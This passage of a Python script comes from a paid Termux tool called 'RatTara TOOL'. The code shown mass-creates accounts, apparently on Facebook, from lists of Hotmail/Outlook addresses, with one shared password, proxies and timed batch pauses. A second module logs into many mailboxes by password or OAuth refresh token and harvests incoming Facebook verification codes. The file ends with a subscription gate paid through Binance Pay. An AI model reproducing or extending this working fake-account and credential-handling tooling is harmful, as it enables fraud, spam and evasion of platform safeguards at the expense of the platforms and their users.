    h_banner()
    items = [("1", GR, "Create with hotmail / outlook"),
             ("2", MAG, "Name country (%s)" % geo(cfg.get("name_cc") or "1")[0]),
             ("0", RD, "Back")]
    _edge("+", "-", "+", DEEP)
    _hrow("HOTMAIL MENU", DEEP)
    _edge("+", "-", "+", DEEP)
    for k, col, label in items:
        line = " [%s]  %s" % (k, label)
        w(B + DEEP + " |" + R + B + col + line + R + " " * max(1, CW - len(line)) + B + DEEP + "|" + R)
    _edge("+", "-", "+", DEEP)
    w(DEEP + "  pass " + R + PALE + v_mask(cfg["password"]) + R)
    w()
    try:
        return input(MAG + "  > " + R).strip().lower()
    except EOFError:
        return "0"


def h_collect(cfg, preset=None):
    if preset:
        return preset
    h_banner()
    w(B + MAG + "  MAIL LIST" + R); rule()
    w(DEEP + "  one mail per line, empty line = start   'f' = /sdcard file" + R)
    w()
    buf = []
    while True:
        try:
            raw = input(WHITE + "  #%d : " % (len(buf) + 1) + R).strip()
        except EOFError:
            break
        if not raw:
            if buf:
                break
            continue
        if raw.lower() == "f":
            for mail in h_load_file():
                if mail not in buf:
                    buf.append(mail)
            continue
        got = h_parse(raw)
        if not got:
            w(RD + "  bad mail." + R); continue
        for mail in got:
            if mail in buf:
                continue
            buf.append(mail)
            w(GR + "  + %s" % mail + R)
    return buf


def h_load_file():
    h_banner()
    w(B + MAG + "  LOAD FILE" + R); rule()
    w(DEEP + "  path (e.g. /sdcard/Download/hotmail.txt)   Enter = hotmail.txt" + R)
    p = input(MAG + "  path : " + R).strip().strip("'\"") or H_LIST
    if not os.path.exists(p):
        w(RD + "  not found." + R); pause(); return []
    try:
        with open(p, errors="ignore") as f:
            got = h_parse(f.read())
    except Exception:
        w(RD + "  read fail." + R); pause(); return []
    if got:
        try:
            with open(H_LIST, "w", encoding="utf-8") as f:
                f.write("\n".join(got) + "\n")
            chmod600(H_LIST)
        except Exception:
            pass
    w(GR + "  loaded %d." % len(got) + R); pause()
    return got


def h_name_screen(cfg):
    cc = _cc_pick("NAME COUNTRY", cfg.get("name_cc") or "1")
    cfg["name_cc"] = cc
    h_save_cfg(cfg)
    w(GR + "  name country -> %s (+%s)" % (geo(cc)[0], cc) + R); pause()


def h_run(cfg, jobs=None):
    if not cfg["password"]:
        h_banner()
        w(B + MAG + "  FB PASSWORD" + R); rule()
        w(DEEP + "  one password for all accounts" + R); w()
        while True:
            p = input(DEEP + "  password : " + R).strip()
            if len(p) >= 6:
                cfg["password"] = p
                h_save_cfg(cfg)
                break
            w(RD + "  min 6 chars." + R)
    if jobs is None:
        jobs = h_collect(cfg)
    if not jobs:
        return
    proxies = v_load_proxies()
    h_banner()
    w(B + GR + "  ENGINE STARTED" + R); rule()
    w(DEEP + "  queue: " + R + CYAN + str(len(jobs)) + R + DEEP + "  name: " + R +
      YLW + geo(cfg.get("name_cc") or "1")[0] + R)
    w()
    ok = cf = fail = 0
    for i, mail in enumerate(jobs, 1):
        hud(ok, cf, fail)
        w()
        sp = Spin("creating mailbox account"); sp.start()
        try:
            r = h_create_account(mail, cfg, proxies)
        except KeyboardInterrupt:
            sp.stop(); w(YLW + "\n  interrupted." + R); break
        except Exception as e:
            r = {"status": "FAIL", "name": "-", "pass": cfg["password"], "phone": mail,
                 "uid": "", "cookies": {}, "err": type(e).__name__, "gender": "1",
                 "dob": (1, 1, 2000), "dev": "-", "country": "-"}
        sp.stop()
        acc_view(i, r)
        if r["status"] == "OK" and h_save_ok(r):
            w(B + "  " + GR + "-> saved: " + R + DIM + out_path(H_SUCCESS) + R)
        if r["status"] == "OK":
            ok += 1
        elif r["status"] in ("CONFIRM", "CHECKPOINT"):
            cf += 1; v_push_pending(r)
        else:
            fail += 1
        w()
        if i < len(jobs):
            d = int(cfg.get("delay", 40))
            b = int(cfg.get("batch", 5) or 0)
            if b and i % b == 0:
                d *= 4
                w(YLW + "  batch break %ds - toggle data" % d + R)
            else:
                w(DEEP + "  %ds delay..." % d + R)
            time.sleep(d)
            w()
    hud(ok, cf, fail)
    pause()


def tool_hotmail():
    cfg = h_load_cfg()
    v_base_cookies()
    while True:
        ch = h_menu(cfg)
        if ch == "1":
            h_run(cfg)
        elif ch == "2":
            h_name_screen(cfg)
        elif ch == "0":
            return


# ============================ hotmail inbox ============================
I_LIST = os.path.join(BASE, "inbox.txt")
I_CLIENTS = ["9e5f94bc-e8a4-4e73-b8c6-24f83ed41b0c",
             "d3590ed6-52b3-4102-aeff-aad2292ab01c",
             "000000004C12AE6F"]
I_SCOPES = ("https://outlook.office.com/IMAP.AccessAsUser.All offline_access",
            "https://outlook.office.com/.default offline_access",
            "https://outlook.office.com/IMAP.AccessAsUser.All")
IMAP_MON = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]
I_MAIL = re.compile(r"([A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,})")
I_UUID = re.compile(r"^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-"
                    r"[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$")


def i_parse(raw):
    out, seen = [], set()
    for l in (raw or "").splitlines():
        l = l.strip().strip(",")
        if not l or l.startswith("#"):
            continue
        m = I_MAIL.search(l)
        if not m:
            continue
        mail = m.group(1).lower()
        rest = [p.strip() for p in re.split(r"[|;,\t ]+", l[m.end():].lstrip("|:;, ")) if p.strip()]
        pw = tok = cid = ""
        for p in rest:
            if I_UUID.match(p):
                cid = p
            elif len(p) >= 40:
                tok = p
            elif not pw:
                pw = p
        if mail in seen:
            continue
        seen.add(mail)
        out.append((mail, pw, tok, cid))
    return out


def i_imap_date(ts):
    t = time.gmtime(ts)
    return "%02d-%s-%d" % (t.tm_mday, IMAP_MON[t.tm_mon - 1], t.tm_year)


def i_imap_login(mail, pw):
    err = ""
    for host in ("outlook.office365.com", "imap-mail.outlook.com"):
        try:
            m = imaplib.IMAP4_SSL(host, 993)
            m.login(mail, pw)
            return m, ""
        except Exception as e:
            err = "basic: %s" % type(e).__name__
    return None, err


def i_access_token(rt, cid=""):
    ids = ([cid] if cid else []) + I_CLIENTS
    last = ""
    for url in ("https://login.microsoftonline.com/consumers/oauth2/v2.0/token",
                "https://login.live.com/oauth20_token.srf"):
        for c in ids:
            for sc in I_SCOPES:
                try:
                    r = plain_requests.post(url, timeout=25, data={
                        "client_id": c, "grant_type": "refresh_token",
                        "refresh_token": rt, "scope": sc})
                    j = r.json()
                    if j.get("access_token"):
                        return j["access_token"], ""
                    last = str(j.get("error_description") or j.get("error") or "")[:80]
                except Exception as e:
                    last = type(e).__name__
    return "", last or "refresh fail"


def i_imap_oauth(mail, tok, cid=""):
    at = ""
    err = ""
    if tok.startswith("M.C") and len(tok) > 200:
        at = tok
    if not at:
        at, err = i_access_token(tok, cid)
        if not at:
            return None, err
    for host in ("outlook.office365.com", "imap-mail.outlook.com"):
        try:
            m = imaplib.IMAP4_SSL(host, 993)
            auth = "user=%s\x01auth=Bearer %s\x01\x01" % (mail, at)
            m.authenticate("XOAUTH2", lambda _x: auth.encode())
            return m, ""
        except Exception as e:
            err = "imap %s: %s" % (host, str(e)[:55])
    return None, err


def i_open(mail, pw, tok, cid=""):
    why = []
    if tok:
        m, err = i_imap_oauth(mail, tok, cid)
        if m:
            return m, "token", ""
        why.append(err or "token fail")
    if pw:
        m, err = i_imap_login(mail, pw)
        if m:
            return m, "pass", ""
        why.append(err or "pass fail")
    if not pw and not tok:
        why.append("no pass/token")
    return None, "", ", ".join(why)


def i_test(job):
    mail, pw, tok, cid = job
    m, how, why = i_open(mail, pw, tok, cid)
    if m:
        w(B + "  " + GR + "OK " + mail + DEEP + " [" + how + "]" + R)
        try:
            m.select("INBOX", readonly=True)
            _, d = m.search(None, "ALL")
            w(DEEP + "  inbox msgs: %d" % (len(d[0].split()) if d and d[0] else 0) + R)
            m.logout()
        except Exception as e:
            w(RD + "  select fail %s" % type(e).__name__ + R)
        return True
    w(B + "  " + RD + "FAIL " + mail + R + DEEP + " (" + (why or "?") + ")" + R)
    return False


def i_mail_text(raw):
    try:
        msg = emaillib.message_from_bytes(raw)
    except Exception:
        return raw.decode("utf-8", "ignore") if isinstance(raw, bytes) else str(raw)
    chunks = []
    for part in msg.walk():
        if part.get_content_maintype() == "multipart":
            continue
        try:
            b = part.get_payload(decode=True) or b""
            chunks.append(b.decode(part.get_content_charset() or "utf-8", "ignore"))
        except Exception:
            continue
    return "\n".join(chunks)


def i_pick_code(txt):
    for rx in (r"[?&]c=(\d{5,8})", r"\b(\d{6})\b", r"\b(\d{5})\b"):
        m = re.search(rx, txt or "")
        if m:
            return m.group(1)
    return ""


def i_subject(raw):
    try:
        msg = emaillib.message_from_bytes(raw)
        return str(make_header(decode_header(msg.get("Subject", ""))))[:55]
    except Exception:
        return ""


def i_watch_one(mail, pw, tok, cid, stop):
    m, how, why = i_open(mail, pw, tok, cid)
    if not m:
        w(B + "  " + RD + "login fail " + mail + DEEP + " (" + why + ")" + R)
        return
    w(B + "  " + GR + "connected " + mail + DEEP + " [" + how + "]" + R)
    seen = set()
    try:
        m.select("INBOX", readonly=True)
        _, data = m.search(None, "SINCE", i_imap_date(int(time.time()) - 86400))
        if data and data[0]:
            for n in data[0].split()[-8:]:
                seen.add(n)
        while not stop.is_set():
            try:
                m.select("INBOX", readonly=True)
                _, data = m.search(None, "SINCE", i_imap_date(int(time.time()) - 86400))
                nums = data[0].split() if data and data[0] else []
            except Exception:
                break
            for n in nums:
                if n in seen:
                    continue
                seen.add(n)
                try:
                    _, msg = m.fetch(n, "(RFC822)")
                    raw = msg[0][1]
                except Exception:
                    continue
                txt = i_mail_text(raw)
                if "facebook" not in txt.lower():
                    continue
                code = i_pick_code(txt)
                subj = i_subject(raw)
                ts = time.strftime("%H:%M:%S")
                if code:
                    w(B + "  " + DIM + ts + R + " " + GR + mail + R + " " + B + YLW +
                      "CODE " + code + R + DEEP + "  " + subj + R)
                else:
                    w(DEEP + "  " + ts + " " + mail + "  " + subj + R)
            time.sleep(6)
    except Exception as e:
        w(RD + "  %s: %s" % (mail, type(e).__name__) + R)
    finally:
        try:
            m.logout()
        except Exception:
            pass


def i_run(jobs):
    stop = threading.Event()
    ts = [threading.Thread(target=i_watch_one, args=(m, p, t, c, stop), daemon=True)
          for m, p, t, c in jobs]
    for t in ts:
        t.start()
    w()
    w(DEEP + "  %d inbox watch | Ctrl+C stop" % len(jobs) + R)
    w()
    try:
        while any(t.is_alive() for t in ts):
            time.sleep(0.5)
    except KeyboardInterrupt:
        stop.set()
        w(YLW + "  stopping..." + R)
        time.sleep(1.0)
    stop.set()


def i_head():
    global WIDTH, CW
    WIDTH = _tw()
    CW = min(WIDTH, 44)
    clr()
    for ln, c in zip(BANNER, GGRAD):
        w(B + c + ln + R)
    w()
    w(B + MAG + "      T  O  O  L" + R + DEEP + "  |  Hotmail Inbox Reader" + R)
    rule()
    w(DEEP + "  format: mail|pass|token|clientid" + R)
    w(DEEP + "  token is used first (OAuth), pass is fallback" + R)
    rule()
    w()


def i_menu():
    i_head()
    items = [("1", GR, "Watch inbox (manual)"), ("2", CYAN, "Watch list (/sdcard)"),
             ("3", MAG, "Test login"), ("0", RD, "Back")]
    _edge("+", "-", "+", DEEP)
    for k, col, label in items:
        line = " [%s]  %s" % (k, label)
        w(B + DEEP + " |" + R + B + col + line + R + " " * max(1, CW - len(line)) + B + DEEP + "|" + R)
    _edge("+", "-", "+", DEEP)
    w()
    try:
        return input(MAG + "  > " + R).strip().lower()
    except EOFError:
        return "0"


def i_collect():
    i_head()
    w(B + MAG + "  INBOX LIST" + R); rule()
    w(DEEP + "  mail|pass|token|clientid   (empty = start)   'f' = /sdcard file" + R); w()
    buf = []
    while True:
        try:
            raw = input(WHITE + "  #%d : " % (len(buf) + 1) + R).strip()
        except EOFError:
            break
        if not raw:
            if buf:
                break
            continue
        if raw.lower() == "f":
            for j in i_load_file():
                if not any(b[0] == j[0] for b in buf):
                    buf.append(j)
            continue
        got = i_parse(raw)
        if not got:
            w(RD + "  bad line." + R); continue
        for j in got:
            if any(b[0] == j[0] for b in buf):
                continue
            buf.append(j)
            w(GR + "  + %s" % j[0] + R)
    return buf


def i_load_file():
    i_head()
    w(B + MAG + "  LOAD FILE" + R); rule()
    w(DEEP + "  path (e.g. /sdcard/Download/inbox.txt)   Enter = inbox.txt" + R)
    p = input(MAG + "  path : " + R).strip().strip("'\"") or I_LIST
    if not os.path.exists(p):
        w(RD + "  not found." + R); pause(); return []
    try:
        with open(p, errors="ignore") as f:
            got = i_parse(f.read())
    except Exception:
        w(RD + "  read fail." + R); pause(); return []
    if got:
        try:
            with open(I_LIST, "w", encoding="utf-8") as f:
                f.write("\n".join("|".join(x) for x in got) + "\n")
            chmod600(I_LIST)
        except Exception:
            pass
    w(GR + "  loaded %d." % len(got) + R); pause()
    return got


def tool_inbox():
    while True:
        ch = i_menu()
        if ch == "1":
            jobs = i_collect()
            if jobs:
                i_run(jobs)
                pause()
        elif ch == "2":
            jobs = i_load_file()
            if jobs:
                i_run(jobs)
                pause()
        elif ch == "3":
            jobs = i_collect()
            if jobs:
                for j in jobs:
                    i_test(j)
                pause()
        elif ch == "0":
            return


# ============================ rattara subscription & binance pay ============================
API_URL = "https://rattarasms.com/admin/api.php"
PAY_URL = "https://rattarasms.com/admin/pay.php"
APP_VERSION = "2.0.0"
RATTARA_DIR = Path.home() / ".rattara"
RATTARA_DIR.mkdir(parents=True, exist_ok=True)
DEVICE_FILE = RATTARA_DIR / ".rattara_device.json"
PAY_TIMEOUT_SECONDS = 20
INBOX = "@RatTaraXOTP"
TAKA_PRICES = {"15D": "450 TAKA", "30D": "750 TAKA"}
_DEVICE_CACHE = None


def _cut_bytes(text, limit):
    return text.encode("utf-8")[:limit].decode("utf-8", "ignore")


def _platform_name():
    return "Android/Termux" if IS_TERMUX else platform.system()


def _write_private_json(path, data):
    try:
        path.write_text(json.dumps(data, indent=2), encoding="utf-8")
        chmod600(path)
        return True
    except OSError:
        return False


def load_device():
    global _DEVICE_CACHE
    if _DEVICE_CACHE is not None:
        return _DEVICE_CACHE
    saved = {}
    try:
        loaded = json.loads(DEVICE_FILE.read_text(encoding="utf-8"))
        if isinstance(loaded, dict):
            saved = loaded
    except (OSError, ValueError):
        pass

    ident = saved.get("device_id")
    secret = saved.get("device_secret")
    changed = False
    if not (isinstance(ident, str) and 8 <= len(ident) <= 191):
        ident, changed = "RATTARA-" + secrets.token_hex(8).upper(), True
    if not (isinstance(secret, str) and len(secret) == 64):
        secret, changed = secrets.token_hex(32), True
    if changed and not _write_private_json(DEVICE_FILE, {"device_id": ident, "device_secret": secret}):
        w(B + RD + "\n  Cannot save the device file. Check storage and permissions.\n" + R)
        sys.exit(1)
    _DEVICE_CACHE = (ident, secret)
    return _DEVICE_CACHE


def rattara_device_id():
    return load_device()[0]


def _post_json(url, payload):
    try:
        response = plain_requests.post(
            url,
            json=payload,
            headers={
                "Accept": "application/json",
                "User-Agent": f"RatTara-Client/{APP_VERSION}",
            },
            timeout=PAY_TIMEOUT_SECONDS,
        )
    except plain_requests.exceptions.SSLError:
        return {}, None, "TLS certificate verification failed"
    except plain_requests.exceptions.Timeout:
        return {}, None, "server did not respond in time"
    except plain_requests.exceptions.ConnectionError:
        return {}, None, "could not connect, check your internet"
    except plain_requests.exceptions.RequestException as exc:
        return {}, None, f"request error: {type(exc).__name__}"

    try:
        data = response.json()
    except ValueError:
        data = {"message": "The server returned a non-JSON response."}
    if not isinstance(data, dict):
        data = {}
    return data, response.status_code, None


def check_subscription():
    ident, secret = load_device()
    data, status, error = _post_json(API_URL, {
        "device_id": ident,
        "device_secret": secret,
        "device_name": _cut_bytes(platform.node() or "Termux device", 120),
        "platform": _cut_bytes(_platform_name(), 50),
        "app_version": APP_VERSION,
    })
    if error:
        return {}, error
    if status != 200 or data.get("success") is not True:
        return {}, data.get("message") or f"server error {status}"
    return data, None


def _pay_call(action, **extra):
    ident, secret = load_device()
    payload = {"action": action, "device_id": ident, "device_secret": secret}
    payload.update(extra)
    return _post_json(PAY_URL, payload)


def _try_copy(text):
    for cmd in (["termux-clipboard-set"], ["pbcopy"], ["wl-copy"], ["xclip", "-selection", "clipboard"]):
        if shutil.which(cmd[0]):
            try:
                import subprocess
                subprocess.run(cmd, input=text.encode(), timeout=3, check=True)
                return True
            except Exception:
                pass
    return False


def _rt_banner(title):
    global WIDTH, CW
    WIDTH = _tw()
    CW = min(WIDTH, 44)
    clr()
    for ln, c in zip(BANNER, BGRAD):
        w(B + c + ln + R)
    w()
    w(B + GREEN + "  C R E A T E" + R + DEEP + "  |  " + R + PALE + title + R)
    rule("-", WIDTH + 2, DEEP)
    w()


def _plans_screen(plans, status_line=None, pay_id="", renewing=False):
    _rt_banner("subscription & binance pay")
    _edge("+", "-", "+", RED)
    _hrow("ADD MORE DAYS" if renewing else "SUBSCRIPTION REQUIRED", RED)
    _edge("+", "-", "+", RED)
    _hrow("PRICE LIST", GREEN)
    _edge("+", "-", "+", RED)
    if plans:
        for i, p in enumerate(plans, 1):
            taka = TAKA_PRICES.get(p["code"], "")
            line = f" [{i}] {p.get('label', p['code']):<9} {taka:<11} {p.get('price', '')} {p.get('currency', '')}".rstrip()
            w(B + RED + " |" + R + B + GR + f" [{i}] " + R + B + AMBER + f"{p.get('label', p['code']):<9} " + R +
              B + GREEN + f"{taka:<11} " + R + B + WHITE + f"{p.get('price', '')} {p.get('currency', '')}" + R +
              " " * max(0, CW - len(line)) + B + RED + "|" + R)
    else:
        _bline("No plans loaded", AMBER)
    _edge("+", "-", "+", RED)
    _kv("BINANCE", f"{pay_id}  (BINANCE PAY, USDT)", YLW)
    _kv("INBOX", INBOX, GREEN)
    _kv("DEVICE", rattara_device_id(), GREEN)
    _edge("+", "-", "+", RED)
    w()
    w(DIM + "  Type a plan number, pay via Binance Pay, then submit Transaction ID." + R)
    back = "q = back" if renewing else "q = quit"
    w(DIM + f"  r = check subscription again    {back}" + R)
    if status_line:
        w()
        w(B + RD + f"  {status_line}" + R)
    w()


def _payment_screen(order):
    _rt_banner("binance pay order")
    _edge("+", "-", "+", GREEN)
    _hrow("PAY WITH BINANCE PAY", GREEN)
    _edge("+", "-", "+", GREEN)
    _kv("PLAN", str(order.get("plan", "")), WHITE)
    _kv("PAY ID", str(order.get("pay_id", "")), YLW)
    _kv("AMOUNT", f"{order.get('amount', '')} {order.get('currency', '')}".strip(), GREEN)
    _kv("VALID", f"{int(order.get('expires_in', 0)) // 60} minutes", WHITE)
    _edge("+", "-", "+", GREEN)
    w()
    if _try_copy(str(order.get("pay_id", ""))):
        w(DIM + "  Pay ID copied to clipboard." + R)
    w(B + YLW + "  Send the exact amount shown, including decimals." + R)
    w(DIM + "  After paying, copy the Transaction ID / Order ID from Binance." + R)
    w()


def pay_flow(renewing=False):
    status_line = None
    last_pay_id = ""
    while True:
        sp = Spin("Loading plans")
        sp.start()
        data, _, error = _pay_call("plans")
        sp.stop()
        if error or not data.get("success"):
            _plans_screen([], "connection problem: " + (error or data.get("message", "plans unavailable")),
                          pay_id=last_pay_id, renewing=renewing)
            again = input(B + RD + "  r = retry, q = quit > " + R).strip().lower()
            if again == "q":
                return False
            continue

        plans = data.get("plans") or []
        last_pay_id = str(data.get("pay_id") or last_pay_id)
        _plans_screen(plans, status_line, last_pay_id, renewing)
        status_line = None
        choice = input(B + RED + "  Plan number > " + R).strip().lower()

        if choice == "q":
            return False
        if choice == "r":
            current, err = check_subscription()
            if current.get("subscribed"):
                return True
            status_line = err or "no active subscription yet"
            continue
        if not choice.isdigit() or not (1 <= int(choice) <= len(plans)):
            status_line = "choose one of the plan numbers"
            continue

        plan = plans[int(choice) - 1]
        sp = Spin("Creating order")
        sp.start()
        order, _, error = _pay_call("order", plan=plan["code"])
        sp.stop()
        if error or not order.get("success"):
            status_line = (("connection problem: " + error) if error else order.get("message", "could not create order"))
            continue

        expires_in = int(order.get("expires_in", 0) or 0)
        created_at = time.time()
        note = None
        while True:
            _payment_screen(order)
            if expires_in > 0 and (time.time() - created_at) > expires_in:
                w(B + YLW + "  Warning: this order timer may have expired." + R)
            if note:
                w(B + RD + f"  {note}" + R)
                note = None
            txn = input(B + RED + "  Transaction ID (b = back, q = quit) > " + R).strip()
            if txn.lower() == "q":
                return False
            if txn.lower() == "b":
                break
            if not txn:
                note = "no transaction ID entered"
                continue

            sp = Spin("Verifying payment with Binance")
            sp.start()
            res, _, error = _pay_call("claim", order_ref=order.get("order_ref"), txn_id=txn)
            sp.stop()
            if error:
                note = "connection problem: " + error
                continue
            if res.get("success") or res.get("code") == "already_paid":
                w(B + GR + "\n  Payment confirmed. Subscription active!\n" + R)
                time.sleep(1.5)
                return True

            note = res.get("message") or "payment could not be verified"
            if res.get("code") in ("expired", "no_order"):
                w(B + RD + f"  {note}" + R)
                pause()
                break


def gate():
    sp = Spin("Checking subscription")
    sp.start()
    data, error = check_subscription()
    sp.stop()
    if error:
        w(B + YLW + f"\n  Could not verify subscription: {error}\n" + R)
        w(DIM + f"  Device ID: {rattara_device_id()}    Support: {INBOX}\n" + R)
        return False
    if data.get("subscribed"):
        return True
    if data.get("status") == "blocked":
        w(B + RD + f"\n  This device is blocked. Contact {INBOX}\n" + R)
        w(DIM + f"  Device ID: {rattara_device_id()}\n" + R)
        return False
    return pay_flow()


# ============================ launcher ============================
def intro():
    clr()
    for ln, c in zip(BANNER, GGRAD):
        w(B + c + ln + R)
        time.sleep(0.04)
    w()
    w(B + GOLD + "      T  O  O  L" + R)
    w(B + GOLD2 + "   WHAT VERSION YOU WANT TO USE" + R)
    w()


def launcher_menu(sub_data=None):
    clr()
    for ln, c in zip(BANNER, GGRAD):
        w(B + c + ln + R)
    w()
    w(B + GOLD + "      T  O  O  L" + R)
    w(B + GOLD2 + "   WHAT VERSION YOU WANT TO USE" + R)
    if sub_data and sub_data.get("subscribed"):
        left = int(sub_data.get("seconds_left", 0))
        days, rest = divmod(max(0, left), 86400)
        hours = rest // 3600
        w(DIM + f"  Device: {rattara_device_id()}  |  Left: {days}d {hours}h" + R)
    w()
    w(B + GOLD3 + "  " + "=" * WIDTH + R)
    items = [("1", CYAN, "v3  lite creator"), ("2", MAG, "new fire  geo creator"),
             ("3", GOLD, "hotmail creator"), ("4", GR, "hotmail inbox"),
             ("5", YLW, "add more days"), ("0", RD, "exit")]
    _edge("+", "-", "+", DEEP)
    _grid(items)
    _edge("+", "-", "+", DEEP)
    w()
    try:
        return input(B + GOLD + "  > choose : " + R).strip().lower()
    except EOFError:
        return "0"


def main():
    w(B + GR + "  RatTara TOOL starting..." + R)
    if IS_TERMUX:
        try:
            os.system("termux-wake-lock >/dev/null 2>&1")
        except Exception:
            pass
    if not gate():
        w(B + YLW + "\n  Subscription not active. Exited.\n" + R)
        sys.exit(0)
    intro()
    while True:
        data, error = check_subscription()
        if error:
            w(B + YLW + f"\n  Could not verify subscription: {error}\n" + R)
            sys.exit(1)
        if not data.get("subscribed"):
            if data.get("status") == "blocked" or not pay_flow():
                w(B + YLW + "\n  Subscription not active.\n" + R)
                sys.exit(0)
            continue
        c = launcher_menu(data)
        if c == "1":
            tool_v3()
        elif c == "2":
            tool_newfire()
        elif c == "3":
            tool_hotmail()
        elif c == "4":
            tool_inbox()
        elif c == "5":
            pay_flow(renewing=True)
        elif c == "0":
            clr(); w(B + GOLD + "\n  bye\n" + R); sys.exit(0)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        w(B + RD + "\n\n  stopped.\n" + R)
        sys.exit(0)
